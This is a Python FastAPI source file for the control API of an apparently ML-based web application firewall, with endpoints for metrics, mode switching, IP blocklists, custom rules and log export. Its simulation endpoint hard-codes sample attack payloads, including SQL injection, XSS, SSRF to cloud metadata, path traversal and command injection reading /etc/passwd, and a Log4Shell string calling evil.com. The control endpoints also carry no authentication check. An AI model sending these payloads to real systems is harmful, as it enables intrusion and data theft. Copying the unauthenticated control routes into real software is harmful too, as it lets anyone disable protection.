"""
ZoroWAF - Management Dashboard & Control Plane API
Hosts REST endpoints for:
- Live metrics, threat analytics & SQLite audit history
- Interactive attack sandbox / payload analyzer
- Dynamic mode switching (BLOCK vs MONITOR) & live threshold tuning
- Runtime IP blocklist / auto-ban management & virtual patch rules
- Forensic CSV/JSON audit log export
- Attack traffic simulation trigger
"""
import json
import random
from pathlib import Path
from typing import Optional

from fastapi import FastAPI, Request
from fastapi.responses import HTMLResponse, JSONResponse, PlainTextResponse
from fastapi.staticfiles import StaticFiles
from pydantic import BaseModel

from zorowaf.core.config import config, METADATA_FILE
from zorowaf.core.inspector import RequestInspector
from zorowaf.proxy.reverse_proxy import ZoroProxyService

waf_app = FastAPI(
    title="ZoroWAF - AI Web Application Firewall",
    description="Intelligent Layer 7 Hybrid WAF protecting against SQLi, XSS, SSRF, CMDI, and Path Traversal",
    version="2.0.0",
)

inspector = RequestInspector()
proxy_service = ZoroProxyService(inspector=inspector)

STATIC_DIR = Path(__file__).parent / "static"
STATIC_DIR.mkdir(parents=True, exist_ok=True)

waf_app.mount("/waf/static", StaticFiles(directory=str(STATIC_DIR)), name="waf_static")
waf_app.mount("/static", StaticFiles(directory=str(STATIC_DIR)), name="static")


class AnalyzePayloadRequest(BaseModel):
    payload: str
    location: Optional[str] = "test_sandbox"


class ModeChangeRequest(BaseModel):
    mode: str


class ThresholdChangeRequest(BaseModel):
    threshold: float


class IPPolicyRequest(BaseModel):
    ip: str


class CustomRuleRequest(BaseModel):
    id: str
    name: str
    attack_type: str
    pattern: str
    severity: str = "HIGH"


@waf_app.get("/waf/dashboard", response_class=HTMLResponse)
@waf_app.get("/dashboard", response_class=HTMLResponse)
async def serve_dashboard():
    html_file = STATIC_DIR / "index.html"
    if html_file.exists():
        with open(html_file, "r", encoding="utf-8") as f:
            return f.read()
    return "<h1>Dashboard UI initializing... Please refresh in a moment.</h1>"


@waf_app.get("/api/waf/metrics")
@waf_app.get("/waf/api/metrics")
async def get_metrics():
    """Returns real-time inspection metrics, attack breakdown, and recent log."""
    data = inspector.get_dashboard_metrics()
    data["waf_mode"] = config.MODE
    data["mode"] = config.MODE
    data["block_threshold"] = config.BLOCK_THRESHOLD
    data["suspicious_threshold"] = config.SUSPICIOUS_THRESHOLD
    data["upstream_url"] = config.UPSTREAM_URL
    return data


@waf_app.get("/api/waf/model_info")
@waf_app.get("/waf/api/model_info")
async def get_model_info():
    """Returns trained ML model architecture, CV metrics, and benchmark table."""
    if METADATA_FILE.exists():
        try:
            with open(METADATA_FILE, "r", encoding="utf-8") as f:
                return json.load(f)
        except Exception as e:
            return {"error": str(e)}
    return {"status": "Model metadata not yet generated"}


@waf_app.post("/api/waf/analyze")
@waf_app.post("/waf/api/test_payload")
async def analyze_payload(req: AnalyzePayloadRequest):
    """Interactive endpoint for the Testing Sandbox."""
    result = inspector.classifier.analyze_payload(req.payload)
    return {
        "status": "success",
        "input_payload": req.payload,
        "location": req.location,
        "analysis": result,
        **result,
    }


@waf_app.post("/api/waf/set_mode")
@waf_app.post("/waf/api/toggle_mode")
async def set_mode(req: ModeChangeRequest):
    """Switches WAF operation mode: 'block' or 'monitor'."""
    if req.mode in ("block", "monitor"):
        config.MODE = req.mode
        return {"status": "success", "mode": config.MODE}
    return JSONResponse(status_code=400, content={"error": "Invalid mode. Choose 'block' or 'monitor'."})


@waf_app.post("/api/waf/set_threshold")
async def set_threshold(req: ThresholdChangeRequest):
    """Dynamically adjusts ML block confidence threshold."""
    if 0.30 <= req.threshold <= 0.99:
        config.BLOCK_THRESHOLD = round(req.threshold, 2)
        return {"status": "success", "block_threshold": config.BLOCK_THRESHOLD}
    return JSONResponse(status_code=400, content={"error": "Threshold must be between 0.30 and 0.99."})


@waf_app.post("/api/waf/ip_block")
async def block_ip(req: IPPolicyRequest):
    inspector.rule_engine.add_ip_block(req.ip.strip())
    return {"status": "success", "ip_blocklist": inspector.rule_engine.ip_blocklist}


@waf_app.post("/api/waf/ip_unblock")
async def unblock_ip(req: IPPolicyRequest):
    ip = req.ip.strip()
    inspector.rule_engine.remove_ip_block(ip)
    inspector.rate_limiter.unban_ip(ip)
    return {
        "status": "success",
        "ip_blocklist": inspector.rule_engine.ip_blocklist,
        "banned_ips": inspector.rate_limiter.get_banned_ips(),
    }


@waf_app.get("/api/waf/rules")
async def list_rules():
    return {
        "rules": inspector.rule_engine.rules,
        "ip_blocklist": inspector.rule_engine.ip_blocklist,
        "ip_allowlist": inspector.rule_engine.ip_allowlist,
    }


@waf_app.post("/api/waf/rules")
async def add_rule(req: CustomRuleRequest):
    try:
        rule = inspector.rule_engine.add_rule(
            rule_id=req.id,
            name=req.name,
            attack_type=req.attack_type,
            pattern=req.pattern,
            severity=req.severity,
        )
        return {"status": "success", "rule": rule}
    except Exception as e:
        return JSONResponse(status_code=400, content={"error": f"Invalid regex pattern: {e}"})


@waf_app.get("/api/waf/export")
async def export_audit_logs(format: str = "json", limit: int = 200):
    """Exports persistent SQLite audit logs in CSV or JSON format."""
    if format.lower() == "csv":
        if inspector.storage is not None:
            csv_data = inspector.storage.export_csv(limit=limit)
        else:
            csv_data = "incident_id,timestamp,client_ip,method,path,verdict,attack_type,confidence\n"
        return PlainTextResponse(
            content=csv_data,
            media_type="text/csv",
            headers={"Content-Disposition": "attachment; filename=zorowaf_audit.csv"},
        )
    events = (
        inspector.storage.get_recent_events(limit=limit)
        if inspector.storage is not None
        else list(inspector.event_log)[:limit]
    )
    return {"count": len(events), "events": events}


@waf_app.post("/api/waf/simulate")
@waf_app.post("/waf/api/simulate_burst")
async def trigger_simulation():
    """Triggers a multi-vector burst of benign & attack payloads for live demo."""
    sample_tests = [
        ("GET", "/search", {"q": "ultra lightweight mechanical keyboard"}, {}, b""),
        ("POST", "/login", {}, {}, b'{"username": "admin\' OR \'1\'=\'1", "password": "x"}'),
        ("GET", "/search", {"q": "<script>alert(document.cookie)</script>"}, {}, b""),
        ("POST", "/fetch_preview", {}, {}, b'{"url": "http://169.254.169.254/latest/meta-data/"}'),
        ("GET", "/profile", {"id": "104"}, {}, b""),
        ("POST", "/comments", {}, {}, b'{"content": "<img src=x onerror=alert(1)>"}'),
        ("GET", "/search", {"q": "laptops\' UNION SELECT 1,table_name,3 FROM information_schema.tables--"}, {}, b""),
        ("POST", "/fetch_preview", {}, {}, b'{"url": "http://127.0.0.1:8080/admin"}'),
        ("GET", "/download", {"file": "../../../../etc/passwd"}, {}, b""),
        ("POST", "/ping", {}, {}, b'{"host": "127.0.0.1; cat /etc/passwd"}'),
        ("GET", "/search", {"q": "How to optimize SELECT queries in PostgreSQL?"}, {}, b""),
        ("GET", "/api/users", {}, {"User-Agent": "${jndi:ldap://evil.com/a}"}, b""),
    ]

    for method, path, qp, hdrs, body in sample_tests:
        inspector.inspect_request(
            method=method,
            path=path,
            query_params=qp,
            headers=hdrs,
            body_bytes=body,
            client_ip=f"192.168.1.{random.randint(10, 250)}",
        )

    return {
        "status": "success",
        "simulated_events": len(sample_tests),
        "metrics": inspector.get_dashboard_metrics(),
    }


# Catch-all Reverse Proxy Route
@waf_app.api_route("/{path:path}", methods=["GET", "POST", "PUT", "DELETE", "PATCH", "OPTIONS", "HEAD"])
async def proxy_catchall(request: Request, path: str):
    if path.startswith("waf/") or path.startswith("static/") or path.startswith("api/waf/"):
        return JSONResponse(status_code=404, content={"error": "Not Found"})
    return await proxy_service.handle_request(request)
